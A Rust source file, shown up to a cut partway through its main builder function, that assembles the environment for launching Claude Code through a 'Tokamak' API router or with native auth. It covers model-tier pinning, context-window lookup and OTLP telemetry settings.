// Port of lib/claude-runtime.ts — the launch env-plan builder. The set/unset
// symmetry here is load-bearing: a missed unset leaks native Claude auth into
// router mode (or Tokamak routing into --native). Covered by the tests below,
// ported 1:1 from tests/claude-runtime.test.ts.
//
// Claude has two authentication routes, with optional catalog model pinning:
//   - "tokamak": the Tokamak API router (ANTHROPIC_BASE_URL =
//                config.api_endpoint, ANTHROPIC_AUTH_TOKEN = the user's
//                Tokamak key). Claude Code owns model selection, including when
//                the server selects Claude Pool credentials.
//   - "tokamak models": the same router with explicitly selected catalog models.
//   - "native":  the user's own local ~/.claude auth (all Tokamak/OTEL env stripped).
// There is deliberately NO mode for an arbitrary Anthropic-compatible endpoint
// with a plain API key: such a gateway is reached via "tokamak" (point the
// config's api_endpoint at it).

use std::collections::HashMap;
use std::time::Duration;

use indexmap::IndexMap;
use serde_json::{Map, Value};

use crate::config::{ClaudeModelMetadata, TokamakConfig};
use crate::http::http_get;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ClaudeMode {
    Tokamak,
    TokamakModels,
    Native,
}

#[derive(Debug, Clone, Default, PartialEq)]
pub struct ModelInfo {
    pub id: String,
    pub owned_by: Option<String>,
    /// The row's `display_name` (or `model_display_name`), for the pickers.
    pub display_name: Option<String>,
    /// The row's `context_length` in tokens, for the pickers.
    pub context_length: Option<i64>,
    /// The server's brand group (`group: {id, name, order}`) when
    /// it sends one; the pickers fall back to a built-in vendor table otherwise.
    pub group: Option<ModelGroup>,
}

/// A picker heading: `key` identifies it, `order` sorts it, `name` is shown.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ModelGroup {
    pub key: String,
    pub name: String,
    pub order: i64,
}

impl ModelInfo {
    /// One `/v1/models` row. Rows without a string `id` are skipped; every
    /// other field is optional, so an older server still parses.
    pub fn from_listing_row(row: &Value) -> Option<ModelInfo> {
        let text = |key: &str| {
            row.get(key)
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .map(str::to_string)
        };
        let group = row.get("group").and_then(|group| {
            let key = group.get("id").and_then(Value::as_str)?.trim().to_string();
            let name = group
                .get("name")
                .and_then(Value::as_str)?
                .trim()
                .to_string();
            if key.is_empty() || name.is_empty() {
                return None;
            }
            let order = group.get("order").and_then(Value::as_i64).unwrap_or(0);
            Some(ModelGroup { key, name, order })
        });
        Some(ModelInfo {
            id: row.get("id")?.as_str()?.to_string(),
            owned_by: text("owned_by"),
            display_name: text("display_name").or_else(|| text("model_display_name")),
            context_length: row
                .get("context_length")
                .and_then(Value::as_i64)
                .filter(|tokens| *tokens > 0),
            group,
        })
    }
}

/// Every row of a `/v1/models` payload that carries an id.
pub fn parse_model_listing(data: &Value) -> Vec<ModelInfo> {
    data.get("data")
        .and_then(Value::as_array)
        .map(|rows| {
            rows.iter()
                .filter_map(ModelInfo::from_listing_row)
                .collect()
        })
        .unwrap_or_default()
}

#[derive(Debug, Clone, Default, PartialEq)]
pub struct ClaudeResolvedModels {
    pub default_model: String,
    pub opus_model: String,
    pub sonnet_model: String,
    pub haiku_model: String,
    pub subagent_model: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ClaudeContextSource {
    Cache,
    Builtin,
    None,
    Override,
}

impl ClaudeContextSource {
    pub fn as_str(&self) -> &'static str {
        match self {
            ClaudeContextSource::Cache => "cache",
            ClaudeContextSource::Builtin => "builtin",
            ClaudeContextSource::None => "none",
            ClaudeContextSource::Override => "override",
        }
    }
}

#[derive(Debug, Clone)]
pub struct ClaudeEnvPlan {
    pub mode: ClaudeMode,
    pub env: IndexMap<String, String>,
    pub claude_settings_env: IndexMap<String, String>,
    pub unset_env: Vec<String>,
    pub models: Option<ClaudeResolvedModels>,
    pub context_window: Option<i64>,
    pub compact_pct: Option<i64>,
    pub context_source: ClaudeContextSource,
    // Top-level keys merged into ~/.claude/settings.json (distinct from
    // claude_settings_env, which is merged into settings.json's `env` block).
    pub claude_settings: Option<Map<String, Value>>,
}

/// Advanced-mode overrides. The outer Option means "leave untouched"; the
/// inner Option means "disable for this run" (the TS undefined/null split).
#[derive(Debug, Clone, Default)]
pub struct ClaudeAdvancedEnvOverrides {
    pub timeout_ms: Option<Option<i64>>,
    pub compact_pct: Option<Option<i64>>,
    pub auto_compact_window: Option<Option<i64>>,
    pub disable_nonessential_traffic: Option<bool>,
    pub disable_experimental_betas: Option<bool>,
    pub attribution_header: Option<&'static str>,
}

pub const DEFAULT_CLAUDE_TIMEOUT_MS: i64 = 3_000_000;
pub const DEFAULT_AUTO_COMPACT_PCT: i64 = 80;
pub const DEFAULT_MINIMAX_CONTEXT_WINDOW: i64 = 200_000;
/// Anthropic's documented context window for the Claude line. The 1M window is
/// a per-request beta opt-in rather than the default, so this is what a Claude
/// model is worth assuming when nothing describes it. It is a floor, not a
/// ceiling: a catalog row or a `/v1/models` row that publishes a larger window
/// is taken ahead of it.
pub const DEFAULT_ANTHROPIC_CONTEXT_WINDOW: i64 = 200_000;

pub const TOKAMAK_CLAUDE_MODEL_ENV_KEYS: [&str; 9] = [
    "ANTHROPIC_MODEL",
    "ANTHROPIC_DEFAULT_MODEL",
    "ANTHROPIC_DEFAULT_OPUS_MODEL",
    "ANTHROPIC_DEFAULT_FABLE_MODEL",
    "ANTHROPIC_DEFAULT_SONNET_MODEL",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL",
    "CLAUDE_CODE_SUBAGENT_MODEL",
    // Registers the self-hosted model as a custom model option, which makes Claude
    // Code bypass model-availability validation entirely (so enforceAvailableModels
    // / availableModels can't reject or substitute it) and surfaces it in /model.
    "ANTHROPIC_CUSTOM_MODEL_OPTION",
    "ANTHROPIC_CUSTOM_MODEL_OPTION_NAME",
];

/// ANTHROPIC_BASE_URL, auth, every model key, and the per-run tuning vars —
/// everything a Tokamak launch owns and a native launch must strip.
pub fn tokamak_claude_env_keys() -> Vec<&'static str> {
    let mut keys = vec![
        "ANTHROPIC_BASE_URL",
        "ANTHROPIC_AUTH_TOKEN",
        "ANTHROPIC_CUSTOM_HEADERS",
        "ANTHROPIC_API_KEY",
    ];
    keys.extend(TOKAMAK_CLAUDE_MODEL_ENV_KEYS);
    keys.extend([
        "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",
        "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS",
        "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE",
        "CLAUDE_CODE_AUTO_COMPACT_WINDOW",
        "CLAUDE_CODE_ENABLE_GATEWAY_MODEL_DISCOVERY",
        "API_TIMEOUT_MS",
    ]);
    keys
}

pub const NATIVE_CLAUDE_AUTH_ENV_KEYS: [&str; 5] = [
    "CLAUDE_CODE_OAUTH_TOKEN",
    "CLAUDE_CREDENTIALS_JSON_B64",
    "CLAUDE_CODE_USE_BEDROCK",
    "CLAUDE_CODE_USE_VERTEX",
    "CLAUDE_CODE_USE_FOUNDRY",
];

pub const CLAUDE_OTEL_ENV_KEYS: [&str; 23] = [
    "CLAUDE_CODE_ENABLE_TELEMETRY",
    "OTEL_LOG_USER_PROMPTS",
    "OTEL_METRIC_EXPORT_INTERVAL",
    "OTEL_METRICS_INCLUDE_ENTRYPOINT",
    "OTEL_METRICS_INCLUDE_REPOSITORY",
    "OTEL_METRICS_INCLUDE_VERSION",
    "OTEL_EXPORTER_OTLP_ENDPOINT",
    "OTEL_EXPORTER_OTLP_HEADERS",
    "OTEL_EXPORTER_OTLP_PROTOCOL",
    "OTEL_LOGS_EXPORTER",
    "OTEL_LOGS_EXPORT_INTERVAL",
    "OTEL_METRICS_EXPORTER",
    "OTEL_EXPORTER_OTLP_LOGS_ENDPOINT",
    "OTEL_EXPORTER_OTLP_METRICS_ENDPOINT",
    "OTEL_EXPORTER_OTLP_TRACES_ENDPOINT",
    "OTEL_EXPORTER_OTLP_LOGS_HEADERS",
    "OTEL_EXPORTER_OTLP_METRICS_HEADERS",
    "OTEL_EXPORTER_OTLP_TRACES_HEADERS",
    "OTEL_EXPORTER_OTLP_LOGS_PROTOCOL",
    "OTEL_EXPORTER_OTLP_METRICS_PROTOCOL",
    "OTEL_EXPORTER_OTLP_TRACES_PROTOCOL",
    // Carries tokamak.launch.id (see launch::telemetry) beside any operator
    // attributes; cleared with the rest when a launch exports nothing.
    "OTEL_RESOURCE_ATTRIBUTES",
    // The server folds only delta-temporality metric points; a cumulative sum
    // re-states its running total on every flush and would double count.
    "OTEL_EXPORTER_OTLP_METRICS_TEMPORALITY_PREFERENCE",
];

fn has_value(value: &str) -> bool {
    !value.trim().is_empty()
}

fn unique_values(values: Vec<String>) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    values
        .into_iter()
        .filter(|value| !value.trim().is_empty() && seen.insert(value.clone()))
        .collect()
}

/// encodeURIComponent — escapes everything except A-Za-z0-9 - _ . ! ~ * ' ( ).
pub fn encode_uri_component(value: &str) -> String {
    let mut out = String::new();
    for byte in value.bytes() {
        match byte {
            b'A'..=b'Z'
            | b'a'..=b'z'
            | b'0'..=b'9'
            | b'-'
            | b'_'
            | b'.'
            | b'!'
            | b'~'
            | b'*'
            | b'\''
            | b'('
            | b')' => out.push(byte as char),
            _ => out.push_str(&format!("%{byte:02X}")),
        }
    }
    out
}

fn encode_model_catalog_path(model_id: &str) -> String {
    model_id
        .split('/')
        .map(encode_uri_component)
        .collect::<Vec<_>>()
        .join("/")
}

fn build_auth_headers(config: &TokamakConfig) -> Vec<(String, String)> {
    let mut headers = vec![
        (
            "Authorization".to_string(),
            format!("Bearer {}", config.api_key),
        ),
        ("Content-Type".to_string(), "application/json".to_string()),
    ];
    if !config.logging_enabled {
        headers.push(("X-Tokamak-No-Log".to_string(), "true".to_string()));
    }
    headers
}

// Build the comma-separated OTLP header string used to authenticate
// telemetry. Client labels remain caller-declared, not authority.
pub fn build_otlp_headers(api_key: &str) -> String {
    format!("x-api-key={api_key}")
}

pub fn build_client_otlp_headers(api_key: &str, client: &str) -> String {
    format!("{},X-Client-Name={client}", build_otlp_headers(api_key))
}

// Build the standard OTLP exporter env block for clients with exporter support.
// Configuration alone does not add an exporter to a client.
//
// IMPORTANT: OTEL_EXPORTER_OTLP_ENDPOINT is the *base* URL — the OTEL SDK appends
// the signal-specific path (`/v1/logs`, `/v1/metrics`) itself. The server route is
// `/v1/telemetry/users/:userId/v1/logs`, so the base must end at the user segment;
// do NOT append `/v1/logs` here or signals land at `.../v1/logs/v1/logs`.
pub fn build_otel_exporter_env(
    api_endpoint: &str,
    user_id: &str,
    headers: &str,
) -> IndexMap<String, String> {
    let base_url = api_endpoint.trim_end_matches('/');
    IndexMap::from([
        (
            "OTEL_EXPORTER_OTLP_ENDPOINT".to_string(),
            format!(
                "{base_url}/v1/telemetry/users/{}",
                encode_uri_component(user_id)
            ),
        ),
        (
            "OTEL_EXPORTER_OTLP_HEADERS".to_string(),
            headers.to_string(),
        ),
        (
            "OTEL_EXPORTER_OTLP_PROTOCOL".to_string(),
            "http/json".to_string(),
        ),
        ("OTEL_LOGS_EXPORTER".to_string(), "otlp".to_string()),
        ("OTEL_METRICS_EXPORTER".to_string(), "otlp".to_string()),
        // Insights folds delta points only: each flush must carry what happened
        // since the last one, not a running total. Claude Code already exports
        // delta; Pi and Copilot share this block and their SDKs default to
        // cumulative, so the preference is pinned for every client here.
        (
            "OTEL_EXPORTER_OTLP_METRICS_TEMPORALITY_PREFERENCE".to_string(),
            "delta".to_string(),
        ),
        ("OTEL_LOGS_EXPORT_INTERVAL".to_string(), "15000".to_string()),
        // Insights (server: client_sessions) reads the session identity Claude
        // Code stamps on every datapoint by default, and derives liveness from
        // the export cadence: 30 s keeps a live session within one missed
        // export of the server's five-minute window. The three include flags
        // add bounded, low-cardinality attributes the server allowlists
        // (launch mode, app version, repository NAME — never the URL). Prompt
        // content stays off HERE: OTEL_LOG_USER_PROMPTS is set only by the
        // launcher, and only after the server confirms the organization
        // switched prompt summaries on (see prompt_capture_env).
        (
            "OTEL_METRIC_EXPORT_INTERVAL".to_string(),
            "30000".to_string(),
        ),
        (
            "OTEL_METRICS_INCLUDE_ENTRYPOINT".to_string(),
            "true".to_string(),
        ),
        (
            "OTEL_METRICS_INCLUDE_VERSION".to_string(),
            "true".to_string(),
        ),
        (
            "OTEL_METRICS_INCLUDE_REPOSITORY".to_string(),
            "true".to_string(),
        ),
        // The launch id rides on every record as a resource attribute as well
        // as in the export headers, so a record keeps its launch even when a
        // collector in between drops the HTTP headers.
        (
            "OTEL_RESOURCE_ATTRIBUTES".to_string(),
            crate::launch::telemetry::resource_attributes_from_env(),
        ),
    ])
}

pub fn resolve_claude_models(config: &TokamakConfig) -> ClaudeResolvedModels {
    let default_model = config.default_model.clone();
    let or_default = |value: &Option<String>| -> String {
        value
            .clone()
            .filter(|v| !v.is_empty())
            .unwrap_or_else(|| default_model.clone())
    };
    let opus_model = or_default(&config.opus_model);
    let sonnet_model = or_default(&config.sonnet_model);
    let haiku_model = or_default(&config.haiku_model);
    let subagent_model = config
        .claude_subagent_model
        .clone()
        .filter(|v| !v.is_empty())
        .unwrap_or_else(|| sonnet_model.clone());
    ClaudeResolvedModels {
        default_model,
        opus_model,
        sonnet_model,
        haiku_model,
        subagent_model,
    }
}

/// The catalog id behind a Claude Code model name: Claude Code's `[1m]` window
/// marker is client-side only (see `claude_code_model_id`), so a user who
/// types `anthropic/claude-x[1m]` still means the catalog row `anthropic/claude-x`.
/// Every metadata lookup and every catalog request goes through this, or the
/// tagged spelling would miss the cached 1M window and pin the 200k built-in.
pub fn catalog_model_id(model_id: &str) -> &str {
    let trimmed = model_id.trim();
    // `strip_suffix` only splits on a char boundary; a byte-offset slice would
    // panic on an id whose tail is a multi-byte character.
    trimmed
        .strip_suffix("[1m]")
        .or_else(|| trimmed.strip_suffix("[1M]"))
        .map(str::trim_end)
        .unwrap_or(trimmed)
}

/// Whether the id names a model Anthropic publishes, rather than a self-hosted
/// model that merely speaks the Claude protocol. Deliberately narrower than
/// `discovery_covers_model`: that one mirrors Claude Code's substring filter
/// over the picker, while a built-in window is a claim about the model itself
/// and must not be made for somebody else's `claude`-shaped id.
fn is_anthropic_claude_model(model_id: &str) -> bool {
    let id = model_id.trim().to_lowercase();
    match id.split_once('/') {
        Some((owner, name)) => owner == "anthropic" && name.starts_with("claude-"),
        None => id.starts_with("claude-"),
    }
}

pub fn get_known_claude_model_metadata(model_id: &str) -> Option<ClaudeModelMetadata> {
    let context_length = match model_id.trim().to_lowercase().as_str() {
        "minimaxai/minimax-m2.1" | "minimaxai/minimax-m2.7" => DEFAULT_MINIMAX_CONTEXT_WINDOW,
        // What an Anthropic model falls back to when the deployment describes
        // no window for it anywhere: a catalog row whose `context_length` is
        // NULL omits the field entirely. Anthropic's own default beats leaving
        // the window unset for an id Claude Code has never heard of.
        id if is_anthropic_claude_model(id) => DEFAULT_ANTHROPIC_CONTEXT_WINDOW,
        _ => return None,
    };
    Some(ClaudeModelMetadata {
        context_length: Some(context_length),
        supports_tools: None,
        validated_at: Some(crate::config::now_iso()),
        source: Some("builtin".to_string()),
    })
}

pub fn get_stored_claude_model_metadata(
    config: &TokamakConfig,
    model_id: &str,
) -> Option<ClaudeModelMetadata> {
    config.model_metadata_for(catalog_model_id(model_id))
}

/// The window to pin, in the order `get_claude_context_source` reports it: the
/// cached value first, then the built-in default. A cached row carrying only
/// `supports_tools` - what a catalog entry with a NULL `context_length`
/// produces - must not shadow the built-in, or the plan claims a `builtin`
/// source with no window to show for it.
pub fn get_claude_context_window(config: &TokamakConfig, model_id: &str) -> Option<i64> {
    fn published(metadata: Option<ClaudeModelMetadata>) -> Option<i64> {
        metadata
            .and_then(|metadata| metadata.context_length)
            .filter(|length| *length > 0)
    }
    published(get_stored_claude_model_metadata(config, model_id))
        .or_else(|| published(get_known_claude_model_metadata(model_id)))
}

/// The window Claude Code's `[1m]` marker stands for. The marker is a fixed
/// claim, not a scale: Claude Code sizes exactly 1,000,000 tokens for it, so a
/// row publishing anything smaller must stay untagged even when it exceeds
/// the 200k built-in, or the client would size past what the model serves.
pub const CLAUDE_CODE_1M_CONTEXT_WINDOW: i64 = 1_000_000;

/// Claude Code sizes its context window from the model id, not from the
/// deployment: on a non-first-party base URL it is 200k unless the id carries
/// Claude Code's own `[1m]` marker (the `CLAUDE_CODE_AUTO_COMPACT_WINDOW` pin is
/// only an upper bound).
///
/// The marker never reaches the gateway. Claude Code strips it from the model
/// field of every request it builds (in the 2.1.198 build Tokamak pins that is
/// `model:Ju(...)`, where `Ju` is `e.replace(/\[(1|2)m\]/gi,"")`, at all six
/// request sites), and a routed launch against api-stag with the tagged id
/// answered normally while a direct probe with the same tagged id 404s (see
/// `tokamak-services/docs/reference/staging-claude-pool-model-audit-2026-09-07.md`).
/// The backend therefore does not need to understand the marker; the rewrite
/// stays confined to the env vars Claude Code reads.
///
/// The marker is derived from the published window, never from the typed
/// spelling: `anthropic/claude-sonnet-5[1m]` on a 200k row comes back untagged,
/// so the id Claude Code sizes from and the `CLAUDE_CODE_AUTO_COMPACT_WINDOW`
/// pin can never disagree. An Anthropic id whose window is at least 1M is
/// tagged; any other id that carried a marker is returned stripped; an id that
/// carried none is returned exactly as given (the shell-export layer relies on
/// untouched values round-tripping byte for byte).
pub fn claude_code_model_id(config: &TokamakConfig, model_id: &str) -> String {
    let trimmed = model_id.trim();
    let base = catalog_model_id(trimmed);
    let had_marker = base != trimmed;
    if is_anthropic_claude_model(base)
        && get_claude_context_window(config, base)
            .is_some_and(|window| window >= CLAUDE_CODE_1M_CONTEXT_WINDOW)
    {
        return format!("{base}[1m]");
    }
    if had_marker {
        base.to_string()
    } else {
        model_id.to_string()
    }
}

/// `resolve_claude_models` with every tier rewritten through
/// `claude_code_model_id`, so the env pins carry the window marker Claude Code
/// actually reads.
fn claude_code_model_ids(
    config: &TokamakConfig,
    models: &ClaudeResolvedModels,
) -> ClaudeResolvedModels {
    ClaudeResolvedModels {
        default_model: claude_code_model_id(config, &models.default_model),
        opus_model: claude_code_model_id(config, &models.opus_model),
        sonnet_model: claude_code_model_id(config, &models.sonnet_model),
        haiku_model: claude_code_model_id(config, &models.haiku_model),
        subagent_model: claude_code_model_id(config, &models.subagent_model),
    }
}

pub fn get_claude_context_source(config: &TokamakConfig, model_id: &str) -> ClaudeContextSource {
    if get_stored_claude_model_metadata(config, model_id)
        .and_then(|m| m.context_length)
        .is_some_and(|length| length > 0)
    {
        return ClaudeContextSource::Cache;
    }
    if get_known_claude_model_metadata(model_id)
        .and_then(|m| m.context_length)
        .is_some_and(|length| length > 0)
    {
        return ClaudeContextSource::Builtin;
    }
    ClaudeContextSource::None
}

/// Store metadata for a model; returns true when the stored value changed.
pub fn upsert_claude_model_metadata(
    config: &mut TokamakConfig,
    model_id: &str,
    metadata: &ClaudeModelMetadata,
) -> bool {
    let model_id = catalog_model_id(model_id);
    let existing = config.model_metadata_for(model_id);
    if existing.as_ref() == Some(metadata) {
        return false;
    }
    config.set_model_metadata(model_id, metadata);
    true
}

/// Context windows published by `/v1/models`, keyed by lowercased model id.
///
/// The catalog row is enrichment data: when a provider sync never carried a
/// `context_length`, the column stays NULL and the field is omitted from
/// `/v1/models/catalogs/{id}` altogether. The listing is built from the
/// provider models themselves and always carries a window, so it answers what
/// the catalog could not - the common case for Anthropic ids, whose catalog
/// rows are frequently bare.
fn fetch_model_listing_context_windows(
    config: &TokamakConfig,
    timeout: Duration,
) -> HashMap<String, i64> {
    // Usually already fetched by the launch access probe: one listing per
    // process, whichever step asks first.
    let shared =
        crate::launch::slug::fetch_models_listing(&config.api_endpoint, &config.api_key, timeout);
    let Ok(response) = shared.as_ref() else {
        return HashMap::new();
    };
    if !response.ok() {
        return HashMap::new();
    }
    listing_context_windows(&response.json_or_empty())
}

/// The `/v1/models` rows' windows keyed by lowercased id — and, for a row the
/// server lists under a `[1m]` alias, by the catalog id behind it as well.
/// Every lookup goes through `catalog_model_id`, so an aliased row that was
/// keyed only by its listed spelling would never be found. A row listed under
/// the plain id keeps precedence over an alias that strips to the same id.
fn listing_context_windows(payload: &Value) -> HashMap<String, i64> {
    let mut windows = HashMap::new();
    let mut exact = std::collections::HashSet::new();
    for row in payload
        .get("data")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
    {
        let Some(id) = row.get("id").and_then(Value::as_str) else {
            continue;
        };
        let Some(length) = row
            .get("context_length")
            .and_then(Value::as_i64)
            .filter(|value| *value > 0)
        else {
            continue;
        };
        let listed = id.trim().to_lowercase();
        windows.insert(listed.clone(), length);
        exact.insert(listed.clone());
        let catalog = catalog_model_id(id).to_lowercase();
        if catalog != listed && !exact.contains(&catalog) {
            windows.insert(catalog, length);
        }
    }
    windows
}

fn fetch_claude_catalog_metadata(
    config: &TokamakConfig,
    model_id: &str,
    timeout: Duration,
) -> Option<ClaudeModelMetadata> {
    let base_url = config.api_endpoint.trim_end_matches('/');
    let response = http_get(
        &format!(
            "{base_url}/v1/models/catalogs/{}",
            encode_model_catalog_path(catalog_model_id(model_id))
        ),
        build_auth_headers(config),
        Some(timeout),
    )
    .ok()?;
    if !response.ok() {
        return None;
    }
    let data = response.json_or_empty();
    let mut metadata = ClaudeModelMetadata {
        context_length: None,
        supports_tools: None,
        validated_at: Some(crate::config::now_iso()),
        source: Some("api".to_string()),
    };
    if let Some(length) = data
        .get("context_length")
        .and_then(Value::as_i64)
        .filter(|v| *v > 0)
    {
        metadata.context_length = Some(length);
    }
    if let Some(supports) = data.get("supports_tools").and_then(Value::as_bool) {
        metadata.supports_tools = Some(supports);
    }
    if metadata.context_length.is_some() || metadata.supports_tools.is_some() {
        Some(metadata)
    } else {
        None
    }
}

/// Catalog metadata for one model, with the listing standing in for a window
/// the catalog row does not publish. `listing` is a lazily filled cache: a
/// hydrate run makes at most one `/v1/models` request however many ids it
/// covers, and none at all while every catalog row carries its own window.
fn build_claude_model_metadata(
    config: &TokamakConfig,
    model_id: &str,
    timeout: Duration,
    listing: &mut Option<HashMap<String, i64>>,
) -> Option<ClaudeModelMetadata> {
    let mut metadata = fetch_claude_catalog_metadata(config, model_id, timeout);
    if metadata
        .as_ref()
        .and_then(|metadata| metadata.context_length)
        .is_some_and(|length| length > 0)
    {
        return metadata;
    }
    if listing.is_none() {
        *listing = Some(fetch_model_listing_context_windows(config, timeout));
    }
    let window = listing.as_ref().and_then(|windows| {
        windows
            .get(&catalog_model_id(model_id).to_lowercase())
            .copied()
    });
    if let Some(window) = window {
        metadata
            .get_or_insert_with(|| ClaudeModelMetadata {
                validated_at: Some(crate::config::now_iso()),
                source: Some("api".to_string()),
                ..ClaudeModelMetadata::default()
            })
            .context_length = Some(window);
    }
    metadata
}

/// Fetch+cache metadata for each model id; returns true when anything changed.
pub fn hydrate_claude_model_metadata(
    config: &mut TokamakConfig,
    model_ids: &[String],
    timeout: Duration,
) -> bool {
    let mut changed = false;
    let mut listing = None;
    for model_id in unique_values(model_ids.to_vec()) {
        let metadata = build_claude_model_metadata(config, &model_id, timeout, &mut listing)
            .or_else(|| get_known_claude_model_metadata(&model_id));
        let Some(metadata) = metadata else { continue };
        if upsert_claude_model_metadata(config, &model_id, &metadata) {
            changed = true;
        }
    }
    changed
}

/// Whether Claude Code's gateway model discovery will surface this model.
///
/// Discovery fetches `{ANTHROPIC_BASE_URL}/v1/models?limit=1000` and narrows the
/// response with `data.filter(m => /(claude|anthropic)/i.test(m.id))` before
/// anything is cached or shown; a row that fails it never reaches the picker.
/// The predicate reads the `id` field only, as a case-insensitive substring, so
/// the two `contains` below are the same test and not an approximation of it.
/// Mirrored here so Tokamak knows whether the catalog supplies a model's picker
/// row or whether it has to pin the model by hand.
///
/// Read out of the shipped client, Claude Code 2.1.270. It is a client-side
/// filter with no published contract, so re-read it when the picker starts
/// disagreeing with `discovery_covers_only_the_ids_claude_code_keeps`.
pub fn discovery_covers_model(model_id: &str) -> bool {
    let id = model_id.to_lowercase();
    id.contains("claude") || id.contains("anthropic")
}

/// Map the resolved self-hosted models onto the Claude Code model env vars.
///
/// When the catalog model is one discovery covers, Tokamak pins the default and
/// nothing else: Claude Code reads the id, label and description of every other
/// row straight from `/v1/models`, so a tier var here would only duplicate a row
/// discovery already produced. `resolve_claude_models` fans the default model
/// into every tier the config leaves unset, and emitting those copies is what
/// gave `/model` four identical rows — so a tier is emitted only where the user
/// configured something genuinely different.
///
/// A model discovery drops (a self-hosted, non-Claude id) still needs every tier
/// pinned by hand: the proxy serves only that model, and an unpinned tier would
/// fall back to a built-in id it cannot serve.
pub fn build_tokamak_model_env(models: &ClaudeResolvedModels) -> IndexMap<String, String> {
    let mut env = IndexMap::new();
    if has_value(&models.default_model) {
        env.insert("ANTHROPIC_MODEL".to_string(), models.default_model.clone());
        env.insert(
            "ANTHROPIC_DEFAULT_MODEL".to_string(),
            models.default_model.clone(),
        );
    }

    // Without a default there is no session model for discovery to stand behind,
    // so the tiers are pinned the old way rather than left to a built-in id.
    let discovered =
        has_value(&models.default_model) && discovery_covers_model(&models.default_model);
    let pin_tier = |env: &mut IndexMap<String, String>, key: &str, value: &str| {
        if has_value(value) && !(discovered && value == models.default_model) {
            env.insert(key.to_string(), value.to_string());
        }
    };
    pin_tier(&mut env, "ANTHROPIC_DEFAULT_OPUS_MODEL", &models.opus_model);
    if !discovered {
        // Fable is the one tier with an availability gate in front of it, and on
        // any non-first-party base URL that gate answers yes only while
        // ANTHROPIC_DEFAULT_FABLE_MODEL is set. So an unset var does not leak a
        // built-in Fable id to the proxy the way an unset opus or sonnet var
        // would — it withdraws Fast mode instead. Keeping the opus alias here
        // leaves those launches exactly as they were; the discovered branch
        // drops it, because a catalog Tokamak cannot read has no Fable model to
        // name and advertising the opus model under that tier misnames it.
        pin_tier(
            &mut env,
            "ANTHROPIC_DEFAULT_FABLE_MODEL",
            &models.opus_model,
        );
    }
    pin_tier(
        &mut env,
        "ANTHROPIC_DEFAULT_SONNET_MODEL",
        &models.sonnet_model,
    );
    pin_tier(
        &mut env,
        "ANTHROPIC_DEFAULT_HAIKU_MODEL",
        &models.haiku_model,
    );
    pin_tier(
        &mut env,
        "CLAUDE_CODE_SUBAGENT_MODEL",
        &models.subagent_model,
    );

    // Registering the model as a custom option makes Claude Code bypass
    // model-availability validation for it. Discovery already does that for the
    // rows it returns, and the option's name would be the raw id — a worse label
    // than the display name the catalog publishes.
    if !discovered && has_value(&models.default_model) {
        env.insert(
            "ANTHROPIC_CUSTOM_MODEL_OPTION".to_string(),
            models.default_model.clone(),
        );
        env.insert(
            "ANTHROPIC_CUSTOM_MODEL_OPTION_NAME".to_string(),
            models.default_model.clone(),
        );
    }
    env
}

pub fn merge_unset_env(existing: Vec<String>, incoming: &[&str]) -> Vec<String> {
    let mut merged = existing;
    for key in incoming {
        if !merged.iter().any(|k| k == key) {
            merged.push(key.to_string());
        }
    }
    merged
}

/// Claude Code's switch for the `x-claude-code-*` gateway hint headers.
pub const GATEWAY_HINT_HEADERS_ENV: &str = "CLAUDE_CODE_GATEWAY_HINT_HEADERS";

/// Claude Code's tool-search switch (`true`, `false`, `auto`, `auto:N`).
pub const TOOL_SEARCH_ENV: &str = "ENABLE_TOOL_SEARCH";

/// Whether every model this session can send is a Claude model, the only
/// ones Tokamak is known to serve tool search for.
fn tool_search_supported(pin_models: bool, models: &ClaudeResolvedModels) -> bool {
    !pin_models
        || [
            &models.default_model,
            &models.opus_model,
            &models.sonnet_model,
            &models.haiku_model,
            &models.subagent_model,
        ]
        .into_iter()
        .filter(|id| !id.trim().is_empty())
        .all(|id| discovery_covers_model(id))
}

/// The process environment, as the lookup a routed launch reads the
/// operator's own Claude Code switches through.
pub(crate) fn env_lookup(key: &str) -> Option<String> {
    std::env::var(key).ok()
}

/// A routed launch's default for a Claude Code switch, unless the operator's
/// own environment already sets one: an explicit value (for example `0` to
/// opt out) is kept, so the launcher never overrides a deliberate choice.
fn operator_value_or(key: &str, default: &str, lookup: &dyn Fn(&str) -> Option<String>) -> String {
    lookup(key)
        .map(|value| value.trim().to_string())
        .filter(|value| !value.is_empty())
        .unwrap_or_else(|| default.to_string())
}

/// What opting in to the one-hour prompt cache costs, shown wherever the
/// setting is described.
pub const PROMPT_CACHE_1H_COST: &str = "A 1-hour cache write is billed at a higher rate than a 5-minute one (2x base input against 1.25x at Anthropic list price). It pays off only for sessions that pause for more than 5 minutes between turns. Subagents keep the 5-minute cache. Off by default.";

/// The prompt-cache TTL keys for the per-run `--settings` file. Empty unless the user opted in with `claude_prompt_cache_1h`, so a
/// default launch keeps Claude Code's own choice, which is 5 minutes on an API
/// key. When opted in, the main conversation is cached for one hour and the
/// subagents are pinned to five minutes: they are short-lived and rarely
/// resumed, so a 1h write would cost more for nothing. Claude Code's own
/// CLAUDE_CODE_PROMPT_CACHE_TTL / CLAUDE_CODE_SUBAGENT_PROMPT_CACHE_TTL
/// environment variables still take precedence over these settings.
pub fn prompt_cache_ttl_settings(config: &TokamakConfig) -> Map<String, Value> {
    let mut settings = Map::new();
    if config.claude_prompt_cache_1h.unwrap_or(false) {
        settings.insert(
            "promptCacheTtl".to_string(),
            Value::String("1h".to_string()),
        );
        settings.insert(
            "subagentPromptCacheTtl".to_string(),
            Value::String("5m".to_string()),
        );
    }
    settings
}

pub fn build_claude_env_plan(mode: ClaudeMode, config: Option<&TokamakConfig>) -> ClaudeEnvPlan {
    build_claude_env_plan_with(mode, config, &env_lookup)
}

/// build_claude_env_plan with the environment the operator's own switches are
/// read from, so a test does not depend on the shell it runs in.
pub(crate) fn build_claude_env_plan_with(
    mode: ClaudeMode,
    config: Option<&TokamakConfig>,
    lookup: &dyn Fn(&str) -> Option<String>,
) -> ClaudeEnvPlan {
    let Some(config) = config.filter(|_| mode != ClaudeMode::Native) else {
